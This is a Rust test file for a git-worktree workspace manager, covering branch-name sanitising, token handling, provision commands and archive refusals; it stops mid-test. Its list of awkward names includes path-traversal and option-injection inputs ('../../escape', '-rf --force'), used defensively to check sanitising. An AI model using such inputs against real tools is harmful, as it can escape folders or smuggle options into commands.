use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use foundry_holder::protocol::Request;
use foundry_proto::factory::ProjectFactory;
use foundry_proto::ids::{MachineId, ProjectId, SessionId, TerminalId, WorkspaceId};
use foundry_proto::record::{AnyRecord, Record, Session, Terminal, Workspace};
use foundry_proto::settings::Project;
use foundry_proto::state::{SessionState, TerminalState};
use tempfile::TempDir;

use super::Setup as Provision;
use super::*;
use crate::api::files::blocking;
use crate::secrets::{MemorySecrets, Secrets};
use crate::store::Store;
use crate::terminals::Terminals;
use crate::test_holder::HolderStopped;
use crate::test_log::Logged;

mod merge_base;

const WAIT: Duration = Duration::from_secs(20);

/// Names a person might type that git or a shell would take badly.
const AWKWARD: &[&str] = &[
    "fix login",
    "café ☕ täst",
    "../../escape",
    "-rf",
    "--force",
    "a..b",
    "x.lock",
    "feature/login",
    "@{u}",
    "HEAD",
    "...",
    "",
    "  ",
    "~^:?*[\\",
    "tab\there\nnewline",
    ".hidden",
    "trailing.",
    "-",
];

/// `cargo test --workspace` builds the holder beside the test binary's `deps` folder.
fn holder() -> PathBuf {
    let exe = std::env::current_exe().unwrap();
    let path = exe
        .parent()
        .and_then(Path::parent)
        .unwrap()
        .join("foundry-holder");
    assert!(
        path.exists(),
        "{} is not built: run `cargo build -p foundry-holder` first",
        path.display()
    );
    path
}

/// Runs git in `dir` with an identity of its own, and returns its standard output.
fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .args([
            "-c",
            "user.name=Foundry Test",
            "-c",
            "user.email=test@foundry.invalid",
            "-c",
            "commit.gpgsign=false",
            "-c",
            "init.defaultBranch=main",
            "-c",
            "protocol.file.allow=always",
        ])
        .args(args)
        .current_dir(dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?} in {}: {}",
        dir.display(),
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8(out.stdout).unwrap()
}

/// A bare repo standing in for a project's remote, and a clone of it to push from.
struct Remote {
    project: ProjectId,
    bare: PathBuf,
    root: PathBuf,
    head: Mutex<SourceHead>,
}

enum SourceHead {
    Imported { branch: String, commit: String },
    Cloned,
}

impl Remote {
    fn src(&self) -> PathBuf {
        let mut head = self.head.lock().unwrap();
        self.cloned(&mut head)
    }

    fn cloned(&self, head: &mut SourceHead) -> PathBuf {
        let src = self.root.join("src");
        if let SourceHead::Imported { branch, .. } = &*head {
            git(
                &self.root,
                &["clone", "-q", "-b", branch, "remote.git", "src"],
            );
            *head = SourceHead::Cloned;
        }
        src
    }

    fn push(&self, branch: &str, files: &[(&str, &str)]) {
        let mut head = self.head.lock().unwrap();
        if let SourceHead::Imported { commit, .. } = &*head {
            let commit = import(&self.bare, branch, Some(commit), files);
            *head = SourceHead::Imported {
                branch: branch.to_owned(),
                commit,
            };
            return;
        }
        let src = self.cloned(&mut head);
        let current = git(&src, &["branch", "--show-current"]);
        if current.trim() != branch {
            git(&src, &["checkout", "-q", "-B", branch]);
        }
        for (name, text) in files {
            let path = src.join(name);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, text).unwrap();
        }
        git(&src, &["add", "-A"]);
        git(&src, &["commit", "-q", "--allow-empty", "-m", "change"]);
        git(&src, &["push", "-q", "origin", branch]);
    }
}

fn import(bare: &Path, branch: &str, parent: Option<&str>, files: &[(&str, &str)]) -> String {
    use std::io::Write as _;
    let when = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let who = format!("Foundry Test <test@foundry.invalid> {when} +0000");
    let mut stream = format!(
        "commit refs/heads/{branch}\nmark :1\nauthor {who}\ncommitter {who}\ndata 7\nchange\n"
    )
    .into_bytes();
    if let Some(parent) = parent {
        stream.extend_from_slice(format!("from {parent}\n").as_bytes());
    }
    for (name, text) in files {
        let mut path = String::from("\"");
        for c in name.chars() {
            match c {
                '"' => path.push_str("\\\""),
                '\\' => path.push_str("\\\\"),
                '\n' => path.push_str("\\n"),
                c => path.push(c),
            }
        }
        path.push('"');
        stream.extend_from_slice(
            format!("M 100644 inline {path}\ndata {}\n{text}\n", text.len()).as_bytes(),
        );
    }
    stream.extend_from_slice(b"\nget-mark :1\n");
    let mut child = Command::new("git")
        .args(["fast-import", "--quiet"])
        .current_dir(bare)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    child.stdin.take().unwrap().write_all(&stream).unwrap();
    let out = child.wait_with_output().unwrap();
    assert!(
        out.status.success(),
        "git fast-import of {branch} in {}: {}",
        bare.display(),
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8(out.stdout).unwrap().trim().to_owned()
}

/// A script in `dir` that stands in for git: it appends to `git-calls.log` there, per call,
/// whether `FOUNDRY_GIT_TOKEN` is set (never its value), the folder, `GIT_DIR` and
/// `GIT_COMMON_DIR` (paths, empty when unset) and the arguments, then runs the git found before
/// the wrapper was in place.
fn git_wrapper(dir: &Path) -> PathBuf {
    use std::os::unix::fs::PermissionsExt as _;
    let real = Command::new("sh")
        .args(["-c", "command -v git"])
        .output()
        .unwrap();
    let real = String::from_utf8(real.stdout).unwrap();
    let script = dir.join("git-wrapper.sh");
    std::fs::write(
        &script,
        format!(
            "#!/bin/sh\nif [ -n \"$FOUNDRY_GIT_TOKEN\" ]; then t=token; else t=none; fi\n\
             printf '%s\\t%s\\t%s\\t%s\\t%s\\n' \"$t\" \"$(pwd -P)\" \"$GIT_DIR\" \
             \"$GIT_COMMON_DIR\" \"$*\" >> '{}'\n\
             exec '{}' \"$@\"\n",
            dir.join("git-calls.log").display(),
            real.trim()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
    script
}

/// A data directory, the daemon parts workspaces need, and a folder for remotes. Dropping it
/// closes every holder left under the data directory, so no test leaves a process behind.
struct Setup {
    data: TempDir,
    remotes: TempDir,
    me: MachineId,
    store: Arc<Mutex<Store>>,
    terminals: Arc<Terminals>,
    workspaces: Workspaces,
    clock: Arc<crate::clock::FakeClock>,
}

impl Setup {
    fn new() -> Self {
        Self::with(holder(), GIT_WITHIN)
    }

    /// Terminals started with the holder binary at `holder`, and git calls given `git_within`.
    fn with(holder: PathBuf, git_within: Duration) -> Self {
        Self::build(holder, git_within, None, false)
    }

    /// A setup whose git calls are logged, as [`Setup::git_calls`] reads them, and whose
    /// workspaces read GitHub tokens from `secrets`.
    fn with_git_log(secrets: Option<Arc<dyn Secrets>>) -> Self {
        Self::build(holder(), GIT_WITHIN, secrets, true)
    }

    /// A setup whose workspaces read GitHub tokens from `secrets`.
    fn with_secrets(secrets: Arc<dyn Secrets>) -> Self {
        Self::build(holder(), GIT_WITHIN, Some(secrets), false)
    }

    fn build(
        holder: PathBuf,
        git_within: Duration,
        secrets: Option<Arc<dyn Secrets>>,
        log_git: bool,
    ) -> Self {
        // A Unix socket path is at most about 100 bytes, which the system's own temporary
        // folder on macOS would take most of.
        let data = tempfile::Builder::new()
            .prefix("fw")
            .tempdir_in(crate::test_temp::test_temp_root())
            .unwrap();
        let me = MachineId::random();
        let store = Arc::new(Mutex::new(
            Store::open(data.path().join("foundry.db")).unwrap(),
        ));
        let terminals = Arc::new(Terminals::new(me, store.clone(), data.path(), holder));
        let clock = Arc::new(crate::clock::FakeClock::new());
        let workspaces = Workspaces::with_git_within(
            me,
            store.clone(),
            data.path(),
            terminals.clone(),
            git_within,
        )
        .with_clock(clock.clone());
        let workspaces = match secrets {
            Some(secrets) => workspaces.with_secrets(secrets),
            None => workspaces,
        };
        let workspaces = if log_git {
            workspaces.with_git(&git_wrapper(data.path()))
        } else {
            workspaces
        };
        Setup {
            data,
            remotes: tempfile::tempdir().unwrap(),
            me,
            store,
            terminals,
            workspaces,
            clock,
        }
    }

    fn past_the_last_fetch(&self) {
        self.clock.advance(FETCHED_FRESH_FOR);
    }

    /// Every git call a [`Setup::with_git_log`] setup made, oldest first: whether it held the
    /// token, the folder it ran in, its arguments, and the `GIT_DIR` and `GIT_COMMON_DIR` it ran
    /// with, empty when unset.
    fn git_calls(&self) -> Vec<(bool, PathBuf, String, String, String)> {
        let log =
            std::fs::read_to_string(self.data.path().join("git-calls.log")).unwrap_or_default();
        log.lines()
            .map(|line| {
                let mut parts = line.splitn(5, '\t');
                let (token, dir) = (parts.next(), parts.next());
                let (git_dir, common, args) = (parts.next(), parts.next(), parts.next());
                (
                    token == Some("token"),
                    PathBuf::from(dir.unwrap()),
                    args.unwrap_or_default().to_owned(),
                    git_dir.unwrap_or_default().to_owned(),
                    common.unwrap_or_default().to_owned(),
                )
            })
            .collect()
    }

    /// A project in the shared settings whose remote has `files` on `main`.
    fn project(&self, files: &[(&str, &str)]) -> Remote {
        let project = ProjectId::random();
        let root = self.remotes.path().join(project.to_string());
        let bare = root.join("remote.git");
        std::fs::create_dir_all(&root).unwrap();
        git(&root, &["init", "-q", "--bare", "remote.git"]);
        let commit = import(&bare, "main", None, files);
        let remote = Remote {
            project,
            bare,
            root,
            head: Mutex::new(SourceHead::Imported {
                branch: "main".into(),
                commit,
            }),
        };

        let mut store = self.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        settings.projects.push(Project {
            id: project,
            name: "demo".into(),
            repo: remote.bare.to_string_lossy().into_owned(),
        });
        assert!(store.apply_settings(settings).unwrap());
        remote
    }

    fn clones(&self) -> PathBuf {
        self.data.path().join("clones")
    }

    fn clone_of(&self, project: ProjectId) -> PathBuf {
        self.clones().join(format!("{project}.git"))
    }

    /// Where a P1 create left the worktree of `branch`: `worktrees/<project>/<branch>`.
    fn legacy(&self, project: ProjectId, branch: &str) -> PathBuf {
        self.data
            .path()
            .join("worktrees")
            .join(project.to_string())
            .join(branch)
    }

    /// The folder of the newest workspace record of `project` with `branch`, when there is one,
    /// else the legacy folder, where the sweep tests make worktrees by hand to stand in for P1's.
    fn worktree(&self, project: ProjectId, branch: &str) -> PathBuf {
        let id = {
            let store = self.store.lock().unwrap();
            store
                .since(self.me, 0)
                .unwrap()
                .into_iter()
                .filter_map(|record| match record {
                    AnyRecord::Workspace(r)
                        if r.body.project == project && r.body.branch == branch =>
                    {
                        Some(r.body.id)
                    }
                    _ => None,
                })
                .next_back()
        };
        match id {
            Some(id) => self.folder_of(project, id),
            None => self.legacy(project, branch),
        }
    }

    /// Where a create makes the worktree of workspace `id`.
    fn folder_of(&self, project: ProjectId, id: WorkspaceId) -> PathBuf {
        self.legacy(project, &id.to_string())
    }

    /// The names in `worktrees/<project>/`; none when the folder is not there.
    fn folders(&self, project: ProjectId) -> Vec<String> {
        let dir = self.data.path().join("worktrees").join(project.to_string());
        if dir.exists() {
            names_in(&dir)
        } else {
            Vec::new()
        }
    }

    /// Settings with the factory on for `project`, acting as `login`.
    fn factory_on(&self, project: ProjectId, login: &str) {
        self.factory_on_logins(project, &[login]);
    }

    /// Turns `project`'s factory on with `logins`, in order.
    fn factory_on_logins(&self, project: ProjectId, logins: &[&str]) {
        let mut store = self.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        settings.project_factory.insert(
            project,
            ProjectFactory {
                on: true,
                logins: logins.iter().map(|l| (*l).into()).collect(),
                paused: false,
                ..Default::default()
            },
        );
        assert!(store.apply_settings(settings).unwrap());
    }

    /// The workspace records the store holds.
    fn workspace_records(&self) -> Vec<Record<Workspace>> {
        let store = self.store.lock().unwrap();
        store
            .since(self.me, 0)
            .unwrap()
            .into_iter()
            .filter_map(|record| match record {
                AnyRecord::Workspace(r) => Some(r),
                _ => None,
            })
            .collect()
    }

    async fn make(
        &self,
        remote: &Remote,
        name: &str,
        checkout: Checkout,
        provision: Provision,
        tag: Option<FactoryTag>,
    ) -> Result<WorkspaceId, WorkspaceError> {
        self.workspaces
            .create_with(remote.project, name, checkout, provision, tag)
            .await
    }

    /// A workspace as P1's create left it: its worktree at `worktrees/<project>/<branch>` and
    /// its record written by hand.
    async fn p1_workspace(&self, remote: &Remote, branch: &str) -> (WorkspaceId, PathBuf) {
        let worktree = self.leftover(remote, branch).await;
        let id = WorkspaceId::random();
        let body = Workspace {
            id,
            project: remote.project,
            name: branch.into(),
            branch: branch.into(),
            base: "main".into(),
            setup: None,
        };
        self.workspaces.inner.write_new(body).await.unwrap();
        (id, worktree)
    }

    /// The commit `reference` names in the remote's bare repo.
    fn remote_at(&self, remote: &Remote, reference: &str) -> String {
        git(&remote.bare, &["rev-parse", "--verify", reference])
            .trim()
            .to_owned()
    }

    /// The processes whose command line is exactly `marker`.
    fn processes_with(marker: &str) -> Vec<String> {
        let out = Command::new("ps")
            .args(["-A", "-o", "pid=,args="])
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout)
            .lines()
            // The command itself, not a holder or shell whose arguments hold the script.
            .filter(|l| {
                l.trim_start()
                    .split_once(' ')
                    .is_some_and(|(_, args)| args == marker)
            })
            .map(str::to_owned)
            .collect()
    }

    fn marker(base: u64) -> u64 {
        u64::from(std::process::id()) * 10_000 + base
    }

    async fn create(&self, remote: &Remote, base: &str, name: &str) -> WorkspaceId {
        self.workspaces
            .create(remote.project, base, name)
            .await
            .unwrap_or_else(|e| panic!("create {name:?}: {e}"))
    }

    /// The newest record held for workspace `id`.
    fn record(&self, id: WorkspaceId) -> Option<Record<Workspace>> {
        let store = self.store.lock().unwrap();
        store
            .since(self.me, 0)
            .unwrap()
            .into_iter()
            .filter_map(|record| match record {
                AnyRecord::Workspace(r) if r.body.id == id => Some(r),
                _ => None,
            })
            .next_back()
    }

    fn body(&self, id: WorkspaceId) -> Workspace {
        self.record(id).expect("a workspace record").body
    }

    /// The records of the terminals in workspace `id`.
    fn terminals_of(&self, id: WorkspaceId) -> Vec<Record<Terminal>> {
        let store = self.store.lock().unwrap();
        store
            .since(self.me, 0)
            .unwrap()
            .into_iter()
            .filter_map(|record| match record {
                AnyRecord::Terminal(r) if r.body.workspace == id => Some(r),
                _ => None,
            })
            .collect()
    }

    /// Waits for the workspace's only terminal to exit and returns its record.
    async fn setup_ended(&self, id: WorkspaceId) -> Terminal {
        let deadline = Instant::now() + WAIT;
        loop {
            let terminals = self.terminals_of(id);
            assert_eq!(terminals.len(), 1, "one setup terminal: {terminals:?}");
            if terminals[0].body.state == TerminalState::Exited {
                return terminals[0].body.clone();
            }
            assert!(Instant::now() < deadline, "timed out waiting for setup");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }

    /// A terminal in workspace `id` whose child sleeps until it is hung up.
    async fn sleeper(&self, id: WorkspaceId, cwd: &Path) -> TerminalId {
        let argv = ["/bin/sh", "-c", "sleep 3127"].map(String::from);
        self.terminals.start(id, cwd, &argv, &[]).await.unwrap()
    }

    /// Everything the terminal's child wrote, as kept after it exited.
    async fn screen(&self, id: TerminalId) -> String {
        let (snapshot, _) = self.terminals.attach(id).await.unwrap();
        String::from_utf8_lossy(&snapshot.bytes).into_owned()
    }
}

impl Drop for Setup {
    fn drop(&mut self) {
        use std::io::Write as _;
        let Ok(entries) = std::fs::read_dir(self.data.path().join("terminals")) else {
            return;
        };
        for entry in entries.flatten() {
            if let Ok(mut stream) = std::os::unix::net::UnixStream::connect(entry.path()) {
                let _ = stream.write_all(&Request::Close.encode());
            }
        }
    }
}

fn names_in(dir: &Path) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir)
        .unwrap()
        .flatten()
        .map(|e| e.file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

#[derive(serde::Deserialize)]
struct BranchCase {
    name: String,
    branch: String,
}

#[derive(serde::Deserialize)]
struct BranchCases {
    cases: Vec<BranchCase>,
}

#[test]
fn every_shared_name_makes_the_branch_it_says() {
    let BranchCases { cases } =
        serde_json::from_str(include_str!("../../../../web/src/branch_cases.json")).unwrap();
    assert!(!cases.is_empty());
    for BranchCase { name, branch } in cases {
        assert_eq!(safe_branch(&name), branch, "{name:?}");
    }
}

#[test]
fn every_safe_branch_is_a_valid_branch_and_one_path_part() {
    let long = "a.".repeat(80);
    for name in AWKWARD.iter().copied().chain([long.as_str()]) {
        let branch = safe_branch(name);
        assert!(!branch.is_empty(), "{name:?}");
        assert!(!branch.starts_with(['-', '.']), "{name:?} -> {branch:?}");
        assert!(!branch.contains('/'), "{name:?} -> {branch:?}");
        let ok = Command::new("git")
            .args(["check-ref-format", "--branch", &branch])
            .output()
            .unwrap()
            .status
            .success();
        assert!(ok, "{name:?} -> {branch:?} is not a valid branch");
    }
}

#[tokio::test]
async fn an_awkward_name_becomes_a_branch_and_its_worktree_is_made() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let mut ids = Vec::new();
    for name in ["fix login", "café ☕ täst", "../../escape", "-rf --force"] {
        let id = setup.create(&remote, "main", name).await;
        ids.push(id.to_string());
        let body = setup.body(id);
        assert_eq!(body.name, name);
        assert_eq!(body.branch, safe_branch(name));
        assert_eq!(body.base, "main");
        assert_eq!(body.project, remote.project);

        let worktree = setup.worktree(remote.project, &body.branch);
        assert_eq!(
            std::fs::read_to_string(worktree.join("README.md")).unwrap(),
            "hello\n"
        );
        assert_eq!(
            git(&worktree, &["branch", "--show-current"]).trim(),
            body.branch
        );
        assert_eq!(setup.workspaces.worktree(id).await.unwrap(), worktree);
    }
    // Nothing was made outside the project's own folder of worktrees.
    assert_eq!(
        names_in(setup.data.path().join("worktrees").as_path()).len(),
        1
    );
    // Each folder is named by its workspace's id, whatever the name was.
    ids.sort();
    assert_eq!(setup.folders(remote.project), ids);
}

#[tokio::test]
async fn a_second_workspace_of_a_project_reuses_its_clone_and_fetches() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "one\n")]);
    setup.create(&remote, "main", "first").await;
    let clone = setup.clone_of(remote.project);
    std::fs::write(clone.join("marker"), "kept").unwrap();

    remote.push("next", &[("NEXT.md", "two\n")]);
    let id = setup.create(&remote, "next", "second").await;

    assert_eq!(
        names_in(&setup.clones()),
        [format!("{}.git", remote.project)]
    );
    assert_eq!(
        std::fs::read_to_string(clone.join("marker")).unwrap(),
        "kept"
    );
    let worktree = setup.worktree(remote.project, &setup.body(id).branch);
    assert_eq!(
        std::fs::read_to_string(worktree.join("NEXT.md")).unwrap(),
        "two\n"
    );
}

#[tokio::test]
async fn a_name_whose_branch_exists_is_refused_and_the_first_workspace_is_untouched() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let first = setup.create(&remote, "main", "fix login").await;
    let worktree = setup.worktree(remote.project, "fix-login");
    std::fs::write(worktree.join("work.txt"), "mine").unwrap();

    let err = setup
        .workspaces
        .create(remote.project, "main", "fix-login")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::BranchExists(b) if b == "fix-login"),
        "{err}"
    );
    assert_eq!(
        std::fs::read_to_string(worktree.join("work.txt")).unwrap(),
        "mine"
    );
    assert!(!setup.record(first).unwrap().deleted);
}

#[tokio::test]
async fn a_project_not_in_the_settings_is_refused() {
    let setup = Setup::new();
    let project = ProjectId::random();
    let err = setup
        .workspaces
        .create(project, "main", "x")
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::UnknownProject(p) if p == project));
}

#[tokio::test]
async fn a_base_the_remote_does_not_have_is_refused_and_makes_no_workspace() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let err = setup
        .workspaces
        .create(remote.project, "no-such-branch", "x")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::UnknownBase(b) if b == "no-such-branch"),
        "{err}"
    );
    assert!(err.to_string().contains("no-such-branch"), "{err}");
    assert!(setup.folders(remote.project).is_empty());
    let records = setup.store.lock().unwrap().since(setup.me, 0).unwrap();
    assert!(records.is_empty(), "{records:?}");
}

/// Pushes `trunk` with `TRUNK.md` to `remote` and makes it the remote's default branch, so `main`
/// is there and is not the default.
fn default_trunk(remote: &Remote) {
    remote.push("trunk", &[("TRUNK.md", "trunk\n")]);
    git(&remote.bare, &["symbolic-ref", "HEAD", "refs/heads/trunk"]);
}

#[tokio::test]
async fn an_empty_base_starts_from_the_remotes_default_branch() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    default_trunk(&remote);
    let id = setup.create(&remote, "", "x").await;
    assert_eq!(setup.record(id).unwrap().body.base, "trunk");
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    assert!(worktree.join("TRUNK.md").exists());
}

#[tokio::test]
async fn an_empty_base_of_a_project_with_a_token_starts_from_the_default_branch_and_only_the_fetch_repo_sees_the_token()
 {
    let setup = Setup::with_git_log(Some(secrets_with_token()));
    let remote = setup.project(&[("README.md", "hello\n")]);
    default_trunk(&remote);
    setup.factory_on(remote.project, "rawphp");
    let id = setup.create(&remote, "", "x").await;
    assert_eq!(setup.record(id).unwrap().body.base, "trunk");
    assert!(!fetch_repo_of(&setup, remote.project).exists());
    let data = std::fs::canonicalize(setup.data.path()).unwrap();
    let calls = setup.git_calls();
    assert!(
        calls
            .iter()
            .filter(|(token, ..)| *token)
            .all(
                |(_, dir, args, ..)| dir.starts_with(data.join("fetches")) && !args.contains(TOKEN)
            ),
        "{calls:#?}"
    );
}

#[tokio::test]
async fn an_empty_base_whose_token_ls_remote_fails_makes_no_workspace_and_leaves_no_fetch_repo() {
    let setup = Setup::with_git_log(Some(secrets_with_token()));
    let remote = setup.project(&[("README.md", "hello\n")]);
    default_trunk(&remote);
    setup.factory_on(remote.project, "rawphp");
    // The logging git refuses every `ls-remote`, as a remote that turns the token away does.
    let wrapper = setup.data.path().join("git-wrapper.sh");
    let script = std::fs::read_to_string(&wrapper).unwrap().replacen(
        "#!/bin/sh\n",
        "#!/bin/sh\ncase \" $* \" in *\" ls-remote \"*) echo 'fatal: refused' >&2; exit 128;; esac\n",
        1,
    );
    std::fs::write(&wrapper, script).unwrap();
    let err = setup
        .workspaces
        .create(remote.project, "", "x")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::Git { command, .. } if *command == "ls-remote"),
        "{err}"
    );
    assert!(!fetch_repo_of(&setup, remote.project).exists());
    assert!(setup.folders(remote.project).is_empty());
    assert!(setup.workspace_records().is_empty());
}

#[tokio::test]
async fn an_empty_base_on_a_remote_with_no_default_branch_is_refused_and_makes_no_workspace() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    git(&remote.bare, &["symbolic-ref", "HEAD", "refs/heads/gone"]);
    let err = setup
        .workspaces
        .create(remote.project, "", "x")
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::NoDefaultBase), "{err}");
    assert!(setup.folders(remote.project).is_empty());
    assert!(setup.workspace_records().is_empty());
}

#[tokio::test]
async fn setup_commands_run_in_a_terminal_in_the_worktree() {
    let setup = Setup::new();
    let config =
        "factory:\n  provision:\n    - echo first > first.txt\n    - echo second > second.txt\n";
    let remote = setup.project(&[(".dw/config.yml", config)]);
    let id = setup.create(&remote, "main", "with setup").await;

    let terminal = setup.setup_ended(id).await;
    assert_eq!(terminal.exit_code, Some(0));
    let worktree = setup.worktree(remote.project, "with-setup");
    assert_eq!(
        std::fs::read_to_string(worktree.join("first.txt")).unwrap(),
        "first\n"
    );
    assert_eq!(
        std::fs::read_to_string(worktree.join("second.txt")).unwrap(),
        "second\n"
    );
}

#[tokio::test]
async fn the_workspace_record_names_the_terminal_its_setup_runs_in() {
    let setup = Setup::new();
    let config = "factory:\n  provision:\n    - exit 3\n";
    let remote = setup.project(&[(".dw/config.yml", config)]);
    let id = setup.create(&remote, "main", "named setup").await;

    let terminal = setup.setup_ended(id).await;
    assert_eq!(setup.body(id).setup, Some(terminal.id));
}

#[tokio::test]
async fn a_workspace_with_no_setup_names_no_setup_terminal() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "no setup").await;

    assert_eq!(setup.body(id).setup, None);
    assert!(setup.terminals_of(id).is_empty());
}

#[tokio::test]
async fn a_failing_setup_command_is_reported_and_the_workspace_stays_usable() {
    let setup = Setup::new();
    let config = "factory:\n  provision:\n    - echo one > one.txt\n    - exit 3\n    - echo two > two.txt\n";
    let remote = setup.project(&[(".dw/config.yml", config)]);
    let id = setup.create(&remote, "main", "bad setup").await;

    let terminal = setup.setup_ended(id).await;
    assert_eq!(terminal.exit_code, Some(3));
    let screen = setup.screen(terminal.id).await;
    assert!(screen.contains("setup failed: exit 3"), "{screen:?}");

    let worktree = setup.worktree(remote.project, "bad-setup");
    assert!(worktree.join("one.txt").exists());
    assert!(
        !worktree.join("two.txt").exists(),
        "setup stops at the failure"
    );
    assert!(!setup.record(id).unwrap().deleted);
    // Usable: work can be committed on the workspace's branch.
    git(&worktree, &["add", "one.txt"]);
    git(&worktree, &["commit", "-q", "-m", "fixed by hand"]);
}

#[tokio::test]
async fn a_config_that_cannot_be_read_is_a_failed_setup() {
    let setup = Setup::new();
    let config = "factory:\n  provision: [unclosed\n";
    let remote = setup.project(&[(".dw/config.yml", config)]);
    let id = setup.create(&remote, "main", "broken config").await;

    let terminal = setup.setup_ended(id).await;
    assert_eq!(terminal.exit_code, Some(1));
    let screen = setup.screen(terminal.id).await;
    assert!(screen.contains(".dw/config.yml"), "{screen:?}");
    assert!(setup.worktree(remote.project, "broken-config").exists());
}

#[tokio::test]
async fn a_repo_with_no_config_or_no_provision_runs_no_setup() {
    let setup = Setup::new();
    let bare = setup.project(&[("README.md", "hello\n")]);
    let without = setup.create(&bare, "main", "no config").await;
    assert!(setup.terminals_of(without).is_empty());

    let config = "factory:\n  base: main\n";
    let other = setup.project(&[(".dw/config.yml", config)]);
    let empty = setup.create(&other, "main", "no provision").await;
    assert!(setup.terminals_of(empty).is_empty());
}

#[tokio::test]
async fn archive_with_uncommitted_files_or_unpushed_commits_is_refused_listing_each() {
    let setup = Setup::new();
    let remote = setup.project(&[
        ("README.md", "hello\n"),
        ("keep.txt", "keep\n"),
        ("old.txt", "old\n"),
    ]);
    let id = setup.create(&remote, "main", "dirty").await;
    let worktree = setup.worktree(remote.project, "dirty");
    let terminal = setup.sleeper(id, &worktree).await;

    std::fs::write(worktree.join("committed.txt"), "c").unwrap();
    git(&worktree, &["add", "committed.txt"]);
    git(&worktree, &["commit", "-q", "-m", "not pushed yet"]);
    std::fs::write(worktree.join("README.md"), "changed\n").unwrap();
    std::fs::write(worktree.join("new file.txt"), "new").unwrap();
    std::fs::remove_file(worktree.join("keep.txt")).unwrap();
    git(&worktree, &["mv", "old.txt", "moved.txt"]);

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(
        dirty.uncommitted,
        ["README.md", "keep.txt", "moved.txt", "new file.txt"]
    );
    assert_eq!(dirty.unpushed.len(), 1, "{:?}", dirty.unpushed);
    assert!(dirty.unpushed[0].ends_with(" not pushed yet"), "{dirty:?}");
    let text = dirty.to_string();
    for part in ["README.md", "keep.txt", "new file.txt", "not pushed yet"] {
        assert!(text.contains(part), "{text}");
    }

    // A refusal changes nothing: the worktree and its running terminal are left as they were.
    assert!(worktree.join("new file.txt").exists());
    assert!(!setup.record(id).unwrap().deleted);
    let terminals = setup.terminals_of(id);
    assert_eq!(terminals.len(), 1);
    assert_eq!(terminals[0].body.id, terminal);
    assert!(!terminals[0].deleted);
    assert_eq!(terminals[0].body.state, TerminalState::Running);
}

#[tokio::test]
async fn an_unpushed_commit_alone_is_refused() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "ahead").await;
    let worktree = setup.worktree(remote.project, "ahead");
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "only here"],
    );

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert!(dirty.uncommitted.is_empty(), "{dirty:?}");
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(dirty.unpushed[0].ends_with(" only here"), "{dirty:?}");
    assert!(worktree.exists());
}

#[tokio::test]
async fn an_uncommitted_file_alone_is_refused() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "loose").await;
    let worktree = setup.worktree(remote.project, "loose");
    std::fs::write(worktree.join("draft.txt"), "d").unwrap();

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.uncommitted, ["draft.txt"]);
    assert!(dirty.unpushed.is_empty(), "{dirty:?}");
    assert!(worktree.join("draft.txt").exists());
}

#[tokio::test]
async fn a_commit_on_a_detached_head_is_unpushed_work() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "detached").await;
    let worktree = setup.worktree(remote.project, "detached");
    git(&worktree, &["checkout", "-q", "--detach"]);
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "off the branch"],
    );

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(dirty.unpushed[0].ends_with(" off the branch"), "{dirty:?}");
    assert!(worktree.exists());
}

#[tokio::test]
async fn ignored_files_do_not_hold_up_archive() {
    let setup = Setup::new();
    let remote = setup.project(&[(".gitignore", "build/\n")]);
    let id = setup.create(&remote, "main", "built").await;
    let worktree = setup.worktree(remote.project, "built");
